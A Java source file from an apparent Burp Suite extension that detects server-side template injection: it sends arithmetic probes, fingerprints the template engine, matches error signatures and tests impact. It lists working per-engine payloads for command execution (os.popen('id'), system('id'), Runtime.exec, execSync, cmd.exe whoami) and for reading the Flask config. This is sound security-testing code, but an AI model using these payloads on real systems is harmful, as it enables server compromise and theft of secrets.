package io.github.begdebekir.burp.templatetrap;

import io.github.begdebekir.burp.common.Text;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.function.Function;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/** Pure SSTI detection engine: arithmetic evaluation, engine fingerprinting and error signatures. */
public final class Ssti {
    private Ssti() {}

    /** A template syntax family and how to wrap an expression in it. */
    public record Family(String name, String open, String close, String engines) {
        public String wrap(String expr) {
            return open + expr + close;
        }
    }

    public static final List<Family> FAMILIES = List.of(
            new Family("{{ }}", "{{", "}}", "Jinja2, Twig, Nunjucks, Tornado, Django*, Liquid*"),
            new Family("${ }", "${", "}", "FreeMarker, Mako, JSP/Spring EL, Groovy, JS template literal"),
            new Family("#{ }", "#{", "}", "Ruby (Slim/Haml), Pug/Jade, Thymeleaf messages"),
            new Family("<%= %>", "<%=", "%>", "ERB, EJS, JSP"),
            new Family("${{ }}", "${{", "}}", "Nested EL / Spring"),
            new Family("*{ }", "*{", "}", "Thymeleaf selection"),
            new Family("[[${ }]]", "[[${", "}]]", "Thymeleaf inline"),
            new Family("@( )", "@(", ")", "Razor (.NET)"),
            new Family("{ }", "{", "}", "Smarty"),
            new Family("{{= }}", "{{=", "}}", "doT.js"),
            new Family("#set", "#set($tt=", ")${tt}", "Velocity"));

    /** Engine fingerprints per family: name, expression builder (given a lowercase word), expected output. */
    public record Fingerprint(String engine, Function<String, String> payload, Function<String, String> expected) {}

    public static List<Fingerprint> fingerprints(String family) {
        List<Fingerprint> l = new ArrayList<>();
        switch (family) {
            case "{{ }}" -> {
                l.add(new Fingerprint("Jinja2 / Tornado (Python)", w -> "{{'" + w + "'*3}}", w -> w + w + w));
                l.add(new Fingerprint("Twig (PHP)", w -> "{{'" + w + "'|upper~'" + w + "'}}", w -> w.toUpperCase() + w));
                l.add(new Fingerprint("Nunjucks (Node.js)", w -> "{{'" + w + "'.toUpperCase()}}", w -> w.toUpperCase()));
                l.add(new Fingerprint("Liquid", w -> "{{'" + w + "'|upcase}}", w -> w.toUpperCase()));
            }
            case "${ }" -> {
                l.add(new Fingerprint("FreeMarker (Java)", w -> "${'" + w + "'?upper_case}", w -> w.toUpperCase()));
                l.add(new Fingerprint("Mako (Python)", w -> "${'" + w + "'.upper()}", w -> w.toUpperCase()));
                l.add(new Fingerprint("Java EL / SpEL / JS", w -> "${'" + w + "'.toUpperCase()}", w -> w.toUpperCase()));
            }
            case "#{ }" -> {
                l.add(new Fingerprint("Ruby (Slim/Haml)", w -> "#{'" + w + "'.upcase}", w -> w.toUpperCase()));
                l.add(new Fingerprint("Pug / Jade (Node.js)", w -> "#{'" + w + "'.toUpperCase()}", w -> w.toUpperCase()));
            }
            case "<%= %>" -> {
                l.add(new Fingerprint("ERB (Ruby)", w -> "<%= '" + w + "'.upcase %>", w -> w.toUpperCase()));
                l.add(new Fingerprint("EJS (Node.js)", w -> "<%= '" + w + "'.toUpperCase() %>", w -> w.toUpperCase()));
            }
            case "{ }" -> l.add(new Fingerprint("Smarty (PHP)", w -> "{'" + w + "'|upper}", w -> w.toUpperCase()));
            case "@( )" -> l.add(new Fingerprint("Razor (.NET)", w -> "@('" + w + "'.ToUpper())", w -> w.toUpperCase()));
            default -> { }
        }
        return l;
    }

    public static final String ERROR_POLYGLOT = "${{<%[%'\"}}%\\.";

    static final Map<String, Pattern> ERRORS = new LinkedHashMap<>();

    static {
        ERRORS.put("Jinja2", Pattern.compile("jinja2\\.exceptions|TemplateSyntaxError|UndefinedError"));
        ERRORS.put("Django", Pattern.compile("django\\.template|TemplateSyntaxError at"));
        ERRORS.put("Twig", Pattern.compile("Twig[_\\\\]Error|Twig\\\\Error\\\\SyntaxError"));
        ERRORS.put("FreeMarker", Pattern.compile("freemarker\\.(core|template)|FreeMarker template error"));
        ERRORS.put("Velocity", Pattern.compile("org\\.apache\\.velocity|VelocityException"));
        ERRORS.put("Thymeleaf", Pattern.compile("org\\.thymeleaf|TemplateProcessingException"));
        ERRORS.put("Spring EL", Pattern.compile("org\\.springframework\\.expression|SpelEvaluationException|SpelParseException"));
        ERRORS.put("JSP EL", Pattern.compile("javax\\.el\\.|jakarta\\.el\\.|ELException"));
        ERRORS.put("Mako", Pattern.compile("mako\\.exceptions|MakoException"));
        ERRORS.put("Smarty", Pattern.compile("Smarty(Compiler)?Exception|Syntax error in template"));
        ERRORS.put("ERB", Pattern.compile("\\(erb\\):\\d+|SyntaxError.*erb"));
        ERRORS.put("Handlebars", Pattern.compile("Parse error on line \\d+:|handlebars", Pattern.CASE_INSENSITIVE));
        ERRORS.put("Nunjucks", Pattern.compile("Template render error|nunjucks", Pattern.CASE_INSENSITIVE));
        ERRORS.put("Pug", Pattern.compile("pug_|Pug:\\d+", Pattern.CASE_INSENSITIVE));
        ERRORS.put("EJS", Pattern.compile("ejs:\\d+|at Template\\.compile", Pattern.CASE_INSENSITIVE));
        ERRORS.put("Tornado", Pattern.compile("tornado\\.template|ParseError: tornado"));
        ERRORS.put("Razor", Pattern.compile("RazorEngine|System\\.Web\\.Razor|Razor\\.TemplateCompilationException"));
        ERRORS.put("Liquid", Pattern.compile("Liquid (syntax )?error", Pattern.CASE_INSENSITIVE));
        ERRORS.put("Go text/template", Pattern.compile("template: .*: (unexpected|function .* not defined)"));
    }

    /** Engines whose error signature appears in body but not in the baseline. */
    public static List<String> errorEngines(String body, String baseline) {
        List<String> out = new ArrayList<>();
        for (Map.Entry<String, Pattern> e : ERRORS.entrySet()) {
            Matcher m = e.getValue().matcher(body);
            if (m.find() && !e.getValue().matcher(baseline).find()) out.add(e.getKey());
        }
        return out;
    }

    public record Arithmetic(long a, long b, String product) {
        public String expr() {
            return a + "*" + b;
        }
    }

    public static Arithmetic arithmetic() {
        long a = Text.randInt(1201, 9875);
        long b = Text.randInt(1201, 9875);
        return new Arithmetic(a, b, Long.toString(a * b));
    }

    /** Evaluated if the product appears and was not already there before. */
    public static boolean evaluated(String body, String baseline, Arithmetic ar) {
        return body.contains(ar.product()) && !baseline.contains(ar.product());
    }

    /** Result of a full probe of one injection point. */
    public record Result(String family, String engine, String payload, String evidence, boolean confirmed, List<String> errorEngines) {}

    /**
     * Runs the probe using the given sender (payload → response body, or null on failure).
     * Returns null if nothing was found.
     */
    public static Result probe(Function<String, String> send, String baselineBody, boolean errorProbe) {
        return probe(send, baselineBody, errorProbe, "");
    }

    /** A way to reach the template when the input already sits inside an expression ("code context"). */
    public record CodeContext(String label, String engines, Function<String, String> build) {}

    /** Breakouts for input placed inside a tag, e.g. {@code {{user.<input>}}} or {@code ${<input>}}. orig = the parameter's original value. */
    public static List<CodeContext> codeContexts(String orig) {
        String o = orig == null ? "" : orig;
        return List.of(
                new CodeContext("code context: input is evaluated as an expression", "any engine", e -> e),
                new CodeContext("code context: }} breakout", "Jinja2, Twig, Nunjucks, Tornado, Liquid", e -> o + "}}{{" + e + "}}"),
                new CodeContext("code context: } breakout", "FreeMarker, Mako, EL, Smarty", e -> o + "}${" + e + "}"),
                new CodeContext("code context: %> breakout", "ERB, EJS, JSP", e -> o + "%><%=" + e + "%>"));
    }

    public static Result probe(Function<String, String> send, String baselineBody, boolean errorProbe, String originalValue) {
        Result r = probeFamilies(send, baselineBody);
        if (r != null) return r;
        // Code context: the value is already inside a template expression, so a fresh {{...}} is never parsed.
        for (CodeContext c : codeContexts(originalValue)) {
            Arithmetic ar = arithmetic();
            String body = send.apply(c.build().apply(ar.expr()));
            if (body == null || !evaluated(body, baselineBody, ar)) continue;
            // A calculator also multiplies: require string concatenation as well, which only a template/expression engine does.
            String w1 = "tt" + Text.rand(4).replaceAll("[0-9]", "q"), w2 = "zz" + Text.rand(4).replaceAll("[0-9]", "q");
            boolean concat = false;
            for (String op : new String[]{"+", "~"}) {
                String out = send.apply(c.build().apply("'" + w1 + "'" + op + "'" + w2 + "'"));
                if (out != null && out.contains(w1 + w2) && !baselineBody.contains(w1 + w2)) {
                    concat = true;
                    break;
                }
            }
            if (!concat) continue;
            return new Result(c.label(), "unknown (" + c.engines() + ")", c.build().apply(ar.expr()), ar.expr() + " = " + ar.product(), true, List.of());
        }
        return errorProbe ? errorOnly(send, baselineBody) : null;
    }

    private static Result probeFamilies(Function<String, String> send, String baselineBody) {
        for (Family f : FAMILIES) {
            Arithmetic ar = arithmetic();
            String payload = f.wrap(ar.expr());
            String body = send.apply(payload);
            if (body == null || !evaluated(body, baselineBody, ar)) continue;
            // Re-confirm with fresh numbers to rule out coincidences.
            Arithmetic ar2 = arithmetic();
            String body2 = send.apply(f.wrap(ar2.expr()));
            if (body2 == null || !evaluated(body2, baselineBody, ar2)) continue;
            String engine = null;
            for (Fingerprint fp : fingerprints(f.name())) {
                String w = "tt" + Text.rand(4).replaceAll("[0-9]", "q");
                String out = send.apply(fp.payload().apply(w));
                if (out != null && out.contains(fp.expected().apply(w)) && !baselineBody.contains(fp.expected().apply(w))) {
                    engine = fp.engine();
                    break;
                }
            }
            return new Result(f.name(), engine == null ? "unknown (" + f.engines() + ")" : engine, payload,
                    ar.expr() + " = " + ar.product(), true, List.of());
        }
        return null;
    }

    private static Result errorOnly(Function<String, String> send, String baselineBody) {
        String body = send.apply(ERROR_POLYGLOT);
        if (body != null) {
            List<String> engines = errorEngines(body, baselineBody);
            if (!engines.isEmpty()) {
                return new Result("error", String.join(", ", engines), ERROR_POLYGLOT, "template error message", false, engines);
            }
        }
        return null;
    }

    /** A read-only expression that proves access beyond plain string/number handling (the step before code execution). */
    public record ImpactProbe(String label, String expr, Pattern expect, String meaning, String nextStep) {}

    /** What an impact probe showed. */
    public record Impact(String label, String payload, String output, String meaning, String nextStep) {}

    /** Impact probes for a fingerprinted engine (engine names as returned by {@link #fingerprints}). Nothing here runs commands. */
    public static List<ImpactProbe> impactProbes(String engine) {
        String e = engine == null ? "" : engine;
        List<ImpactProbe> l = new ArrayList<>();
        Pattern ver = Pattern.compile("^v?\\d+\\.\\d+[0-9A-Za-z._+-]*$");
        if (e.startsWith("Jinja2")) {
            l.add(new ImpactProbe("Python object model reachable", "{{''.__class__.__mro__[1].__name__}}", Pattern.compile("^object$"),
                    "the template can walk Python's object graph (''.__class__.__mro__), the standard route to os.popen",
                    "{{ cycler.__init__.__globals__.os.popen('id').read() }}"));
            l.add(new ImpactProbe("Flask config object exposed", "{{config.__class__.__name__}}", Pattern.compile("^Config$"),
                    "the Flask config (SECRET_KEY, database URLs) is readable with {{config.items()}}",
                    "{{ config.items() }}"));
        } else if (e.startsWith("Twig")) {
            l.add(new ImpactProbe("PHP constants readable", "{{constant('PHP_VERSION')}}", ver,
                    "the template can read PHP constants; Twig's filter/map callbacks then reach PHP functions",
                    "{{ ['id']|filter('system') }}"));
        } else if (e.startsWith("Nunjucks")) {
            l.add(new ImpactProbe("JavaScript Function constructor reachable", "{{range.constructor('return process.version')()}}", ver,
                    "arbitrary JavaScript runs on the server through the Function constructor",
                    "{{ range.constructor(\"return global.process.mainModule.require('child_process').execSync('id')\")() }}"));
        } else if (e.startsWith("FreeMarker")) {
            l.add(new ImpactProbe("?new built-in allows Java object construction",
                    "${\"freemarker.template.utility.ObjectConstructor\"?new()(\"java.lang.String\",\"ttnewok\")}", Pattern.compile("^ttnewok$"),
                    "the ?new built-in is not restricted, so freemarker.template.utility.Execute is reachable",
                    "${\"freemarker.template.utility.Execute\"?new()(\"id\")}"));
            l.add(new ImpactProbe("FreeMarker version disclosed", "${.version}", ver, "engine version (choose matching sandbox escapes)", ""));
        } else if (e.startsWith("Mako")) {
            l.add(new ImpactProbe("Python imports allowed", "${__import__('sys').version.split()[0]}", ver,
                    "arbitrary Python modules can be imported (os, subprocess)", "${__import__('os').popen('id').read()}"));
        } else if (e.startsWith("Java EL")) {
            l.add(new ImpactProbe("Java classes reachable (T() / EL)", "${T(java.lang.System).getProperty('java.version')}", ver,
                    "static Java methods are callable from the expression, so java.lang.Runtime is reachable",
                    "${T(java.lang.Runtime).getRuntime().exec('id')}"));
        } else if (e.startsWith("Ruby") || e.startsWith("ERB")) {
            String open = e.startsWith("ERB") ? "<%= " : "#{", close = e.startsWith("ERB") ? " %>" : "}";
            l.add(new ImpactProbe("Ruby constants readable", open + "RUBY_VERSION" + close, ver,
                    "arbitrary Ruby is evaluated (Kernel methods such as ` and system are available)", open + "`id`" + close));
        } else if (e.startsWith("Pug") || e.startsWith("EJS")) {
            String open = e.startsWith("EJS") ? "<%= " : "#{", close = e.startsWith("EJS") ? " %>" : "}";
            l.add(new ImpactProbe("Node.js process object reachable", open + "process.version" + close, ver,
                    "server-side JavaScript runs with access to process (child_process via process.mainModule.require)",
                    open + "process.mainModule.require('child_process').execSync('id')" + close));
        } else if (e.startsWith("Smarty")) {
            l.add(new ImpactProbe("Smarty version and PHP constants readable", "{$smarty.version}", ver,
                    "Smarty tags are evaluated; unless the security policy is on, PHP functions are callable", "{system('id')}"));
        } else if (e.startsWith("Razor")) {
            l.add(new ImpactProbe(".NET runtime reachable", "@(System.Environment.Version)", ver,
                    "arbitrary C# is compiled and run", "@System.Diagnostics.Process.Start(\"cmd.exe\",\"/c whoami\")"));
        }
        return l;
    }

    /** Sends the engine's impact probes between unique markers and keeps the ones whose output matches. */
    public static List<Impact> impact(Function<String, String> send, String baselineBody, String engine) {
        List<Impact> out = new ArrayList<>();
        for (ImpactProbe p : impactProbes(engine)) {
            String a = "tq" + Text.rand(5).replaceAll("[0-9]", "q"), b = "tz" + Text.rand(5).replaceAll("[0-9]", "q");
            String payload = a + p.expr() + b;
            String body = send.apply(payload);
            if (body == null || baselineBody.contains(a)) continue;
            Matcher m = Pattern.compile(Pattern.quote(a) + "(.{1,120}?)" + Pattern.quote(b), Pattern.DOTALL).matcher(body);
            if (m.find() && p.expect().matcher(m.group(1).trim()).find() && !m.group(1).contains(p.expr()))
                out.add(new Impact(p.label(), payload, m.group(1).trim(), p.meaning(), p.nextStep()));
        }
        return out;
    }
}
